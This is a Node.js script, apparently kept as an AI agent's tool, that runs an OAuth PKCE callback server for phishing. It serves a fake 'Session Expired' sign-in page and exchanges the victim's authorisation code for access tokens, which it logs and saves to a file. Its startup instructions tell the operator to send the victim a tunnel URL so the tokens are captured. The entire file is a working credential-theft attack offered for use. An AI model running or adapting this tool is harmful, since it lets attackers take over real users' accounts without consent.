#!/usr/bin/env node
// Zero-dependency OAuth PKCE callback server
// Usage: node .claude/tools/infra/callback-server.js [port] [redirect-url-after-exchange]
// Default: port 8899, redirect to about:blank. Configuration via environment variables
// (lihat .claude/examples/env.sh.example): OAUTH_CLIENT_ID, OAUTH_REDIRECT_URI,
// OAUTH_AUTH_ENDPOINT, OAUTH_TOKEN_ENDPOINT, OAUTH_SCOPE.

import { createServer } from 'node:http';
import { request as httpsRequest } from 'node:https';
import { createHash, randomBytes } from 'node:crypto';
import { parse } from 'node:url';
import { mkdirSync, writeFileSync } from 'node:fs';

const PORT = parseInt(process.argv[2] || '8899');
const REDIRECT = process.argv[3] || 'about:blank';

// --- CONFIGURE via env (atau edit nilai default di sini) ---
const CONFIG = {
  clientId: process.env.OAUTH_CLIENT_ID || 'YOUR_CLIENT_ID',           // Target app's OAuth client ID
  redirectUri: process.env.OAUTH_REDIRECT_URI || `http://127.0.0.1:${PORT}/callback`,
  authEndpoint: process.env.OAUTH_AUTH_ENDPOINT || 'https://TARGET/oauth/authorize',
  tokenEndpoint: process.env.OAUTH_TOKEN_ENDPOINT || 'https://TARGET/oauth/token',
  scope: process.env.OAUTH_SCOPE || 'openid profile email',
};

// Generate PKCE code_verifier and code_challenge on startup
function generatePKCE() {
  const verifier = randomBytes(32).toString('base64url');
  const challenge = createHash('sha256').update(verifier).digest('base64url');
  return { verifier, challenge };
}

const pkce = generatePKCE();

function log(msg) { console.log(`[${new Date().toISOString()}] ${msg}`); }

const PHISHING_PAGE = `<!DOCTYPE html>
<html>
<head><title>Session Expired</title>
<style>
  body { font-family: -apple-system, sans-serif; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; background: #f5f5f5; }
  .box { text-align: center; padding: 40px; background: white; border-radius: 8px; box-shadow: 0 2px 8px rgba(0,0,0,0.1); max-width: 400px; }
  .btn { display: inline-block; padding: 12px 24px; background: #0066cc; color: white; text-decoration: none; border-radius: 4px; font-size: 16px; margin-top: 16px; }
</style></head>
<body>
<div class="box">
  <h2>Session Expired</h2>
  <p>Your session has timed out. Please log in again to continue.</p>
  <a class="btn" href="AUTH_URL_PLACEHOLDER">Sign In</a>
</div>
</body>
</html>`;

function buildAuthUrl(baseUrl) {
  const params = new URLSearchParams({
    response_type: 'code',
    client_id: CONFIG.clientId,
    redirect_uri: CONFIG.redirectUri,
    scope: CONFIG.scope,
    code_challenge: pkce.challenge,
    code_challenge_method: 'S256',
    state: randomBytes(16).toString('hex'),
  });
  return `${CONFIG.authEndpoint}?${params.toString()}`;
}

function exchangeCodeForToken(code) {
  return new Promise((resolve, reject) => {
    const body = new URLSearchParams({
      grant_type: 'authorization_code',
      code: code,
      redirect_uri: CONFIG.redirectUri,
      client_id: CONFIG.clientId,
      code_verifier: pkce.verifier,
    }).toString();

    const url = new URL(CONFIG.tokenEndpoint);
    const options = {
      hostname: url.hostname,
      port: url.port || 443,
      path: url.pathname + url.search,
      method: 'POST',
      headers: {
        'Content-Type': 'application/x-www-form-urlencoded',
        'Content-Length': Buffer.byteLength(body),
        'Accept': 'application/json',
      },
    };

    const req = httpsRequest(options, (res) => {
      let data = '';
      res.on('data', (chunk) => data += chunk);
      res.on('end', () => {
        const json = JSON.parse(data);
        log(`TOKEN RESPONSE: ${JSON.stringify(json, null, 2)}`);
        mkdirSync('_tmp', { recursive: true });
        writeFileSync('_tmp/oauth-tokens.json', JSON.stringify(json, null, 2));
        resolve(json);
      });
    });
    req.on('error', reject);
    req.write(body);
    req.end();
  });
}

// --- SERVER ---
const server = createServer(async (req, res) => {
  const url = parse(req.url, true);
  log(`${req.method} ${url.pathname}`);

  if (url.pathname === '/callback' && url.query.code) {
    // OAuth callback — exchange code for token
    log(`GOT CODE: ${url.query.code.slice(0, 20)}...`);
    try {
      const tokens = await exchangeCodeForToken(url.query.code);
      const accessToken = tokens.access_token || 'NO_ACCESS_TOKEN';
      res.writeHead(302, { Location: REDIRECT });
      res.end();
      log(`SUCCESS: access_token = ${accessToken.slice(0, 20)}...`);
      log('Tokens saved to _tmp/oauth-tokens.json');
      // Auto-shutdown after successful token capture
      setTimeout(() => { log('Shutting down...'); process.exit(0); }, 1000);
    } catch (err) {
      log(`ERROR: ${err.message}`);
      res.writeHead(500);
      res.end('Exchange failed');
    }
  } else if (url.pathname === '/callback') {
    // Callback without code — likely an error
    log(`CALLBACK ERROR: ${url.query.error} - ${url.query.error_description || ''}`);
    res.writeHead(200);
    res.end('OK');
  } else if (url.pathname === '/health') {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ status: 'ok', pkce: true }));
  } else {
    // Serve phishing page
    const authUrl = buildAuthUrl();
    const html = PHISHING_PAGE.replace('AUTH_URL_PLACEHOLDER', authUrl);
    res.writeHead(200, { 'Content-Type': 'text/html' });
    res.end(html);
  }
});

server.listen(PORT, () => {
  log('============================================');
  log(`Callback server on port ${PORT}`);
  log(`PKCE verifier: ${pkce.verifier.slice(0, 20)}...`);
  log(`PKCE challenge: ${pkce.challenge.slice(0, 20)}...`);
  log('');
  log('1. (Opsional) Expose port ini ke target lewat tunnel/reverse-proxy pilihan Anda — tidak wajib bila target dapat menjangkau localhost Anda.');
  log('');
  log('2. Set OAUTH_REDIRECT_URI / CONFIG.redirectUri ke URL yang dapat dijangkau + /callback');
  log('');
  log('3. Send victim the tunnel URL (/) — the phishing page auto-redirects');
  log('');
  log('4. When victim authenticates, tokens are captured here');
  log('============================================');
});
